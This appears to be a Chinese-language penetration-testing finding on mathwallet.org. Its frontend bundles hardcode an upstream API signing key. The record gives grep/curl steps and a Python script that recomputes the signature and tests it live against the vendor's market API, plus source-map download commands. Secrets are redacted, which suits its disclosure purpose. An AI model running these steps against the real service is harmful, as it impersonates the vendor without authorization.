# mathwallet.org 四套前端 bundle 硬编码上游 API 签名密钥：离线复算 + 三态对照验活

## 0. 一句话结论

`/web`、`/evm`、`/polka`、`/nftwallet` 四套生产 bundle 都把 MathWallet 上游 API 的签名密钥写成
JS 字符串字面量，算法明文可见：`code = md5(time + sha256(key + time) + time)`。
匿名下载任意一份 JS，用泄露 key 离线复算 code 即可被上游 market 服务接受（实测返回真实汇率）；
无 code / 错 code 均被拒 —— 证明服务端强校验，且密钥当前有效。

## 1. 适用面与前置

- 目标：mathwallet.org 的四套 Web 钱包前端构建，路径 `/web/`、`/evm/`、`/polka/`、`/nftwallet/`。
- 匿名可达，无需 Cookie / Referer / Token，全部是公开静态资源。
- 出口先探明：本环境 `--noproxy '*'` 直连返回 `http=000`，走默认 HTTP 代理 200。
  **直连失败不等于资产下线**，两种都试。
- 本条目按脱敏规则不存 key 原值，复现时从目标当前 JS 现取（key 可能轮换）。

## 2. 定位 bundle（hash 随版本变化，别写死）

```bash
curl -sk -A 'Mozilla/5.0' -o index.html https://<target>/
grep -oE '/(web|evm|polka|nftwallet)/[^"'"'"']*\.js' index.html | sort -u | head
```

2026-11-10 实测四份（体积可作版本指纹）：

| 路径 | 大小 (B) |
|---|---|
| `/web/assets/index-DlylsdL4.js` | 1,247,193 |
| `/evm/static/js/app.d68ae833.js` | 49,651 |
| `/polka/static/index-Bx0QD_Os.js` | 1,592,049 |
| `/nftwallet/static/js/app.cb4f2dc4.js` | 60,509 |

## 3. 提取签名函数与 key

```bash
grep -o 'getCodeTime(){[^}]*}' index-DlylsdL4.js | head -1
```

原文形态：

```js
getCodeTime(){let r="<REDACTED>",o=Date.parse(new Date)/1e3;
  return"&code="+md5(o+sha256(r+o)+o)+"&time="+o}
```

- key 为 16 字符字符串字面量，四套 bundle 为同一枚。
- 一致性判据：取到 key 后比 `sha256(key)` 前 12 位（实测均为 `545954dba335`）。
  该指纹仅用于比对，不要当唯一判据。
- 压缩产物里可能写成 `A()(t+C()(e+t)+t)`，等价于 md5(sha256(...))，按语义还原即可。

## 4. 离线复算 + 三态对照（核心判据）

```python
import re, hashlib, time, urllib.request

KEY = "<从 bundle 现取>"
t   = str(int(time.time()))                      # 10 位秒级时间戳
code = hashlib.md5((t + hashlib.sha256((KEY + t).encode()).hexdigest() + t).encode()).hexdigest()

base = "https://market.maiziqianbao.net/api/baseCoinPub"
for label, u in [
    ("VALID",   f"{base}?v=1.0&code={code}&time={t}"),
    ("NOCODE",  f"{base}?v=1.0"),
    ("BADCODE", f"{base}?v=1.0&code={'0'*32}&time={t}"),
]:
    try:
        r = urllib.request.urlopen(
            urllib.request.Request(u, headers={"User-Agent": "Mozilla/5.0"}), timeout=20)
        print(label, r.status, r.read(200).decode("utf-8", "replace"))
    except Exception as e:
        print(label, "ERR", e)
```

三态必须同时做，缺一不可：

| 请求 | 实测回显 | 含义 |
|---|---|---|
| 有效 `code`+`time` | `200 {"success":true,"data":{"legal":[{"name":"人民币","alias":"CNY","symbol":"¥","rmb":"1"},{"name":"美元","rmb":"6.67280000"}…]}}` | 签名被接受，返回真实汇率 |
| 不带 `code` | `HTTP 400 Bad Request`（XHTML 错误页） | 缺参被拒 |
| `code=` 32 个 0 | `200 {"success":false,"data":[],"message":"Error"}` | 签名错被拒 |

只有第二条 + 第三条同时成立，才能说明「服务端强校验」，单看一条 200 不算。

**实测记录**
- 2026-11-10 task#235（本次复核，主动验活）：VALID → 200 + 人民币/美元/韩元汇率；NOCODE → 400；
  BADCODE → `success:false`。
- 2026-11-10 task#153（首测）：被动抓包确认页面自身发出的同构请求 200，未主动复算验活。
  本次把结论从「签名被页面使用」升级为「泄露 key 离线复算即可被服务端接受」。

## 5. 附带面：source map 匿名下载（价值在还原接口台账）

```bash
curl -sk -o app.map https://<target>/evm/static/js/app.d68ae833.js.map
head -c 1 app.map     # 必须是 '{'
python3 -c "import json;m=json.load(open('app.map'));print(len(m['sources']),len(m.get('sourcesContent') or []))"
```

- 字段就是 `sources` / `sourcesContent`；两者条数 1:1 才是完整还原。
- 实测：`/evm/static/js/app.d68ae833.js.map` → 200、209,275 B、19/19；
  `/nftwallet/static/js/chunk-292563a4.a1d0964e.js.map` → 200、2,802,751 B、206/206。
- 还原后能直接读到路由表、store、`user`/`util` 工具类，接口台账从「猜路径」变成「读源码」。

## 6. 影响边界（别拔高）

- 可零成本冒用签名身份调用上游行情/汇率/链配置类**只读**接口：配额消耗、身份冒用、
  以官方主体身份留下调用记录。
- 同站 `/web/assets/bitcoin-*.js` 另含 BTC 广播接口 Basic 凭据
  （`username:"mathbtc", password:"<REDACTED>"`，`auth=btoa(user:pass)` 随 POST body 提交到
  `apiBtc/broadcastTx`）—— 属**写操作**，详见同库 id 625，禁止实测。
- 本次未发现该 key 或广播凭据能直达管理会话、用户数据或资金账户，故定 medium。

## 7. 失败常见原因

- **200 但返回 HTML**：SPA 兜底路由把不存在的路径返回 index.html，典型假阳性；
  必须校验首字节 `{` 或 Content-Type，别只看状态码。
- **http=000 / curl fail**：多为出口问题（代理），换 `--noproxy '*'` 或走代理再试一次。
- **404**：文件名 hash 随版本变化；从首页 HTML 的 `<script src>` 或目录清单重新取。
- **grep 不到 `getCodeTime`**：签名函数可能被拆到懒加载 chunk；改搜 `code="+md5(`、
  `sha256(` 或 `baseCoinPub` 反查引用文件。
- **map 解析 0 文件**：map 为多段结构（`sections[]`），需递归解析 `sections[].map`。
- **复算后仍 `success:false`**：① `time` 与 `code` 必须同源同一秒；② key 已轮换，重取；
  ③ 拼接顺序是 `time + sha256(key+time) + time`，不是常见 HMAC 写法。

## 8. 关联

- 同库 **id 625**：`/web/assets/bitcoin-*.js` 的 BTC 广播 Basic 凭据（另一条面，写操作）。
- 通用 playbook：SPA webpack sourcemap 匿名下载与源码还原。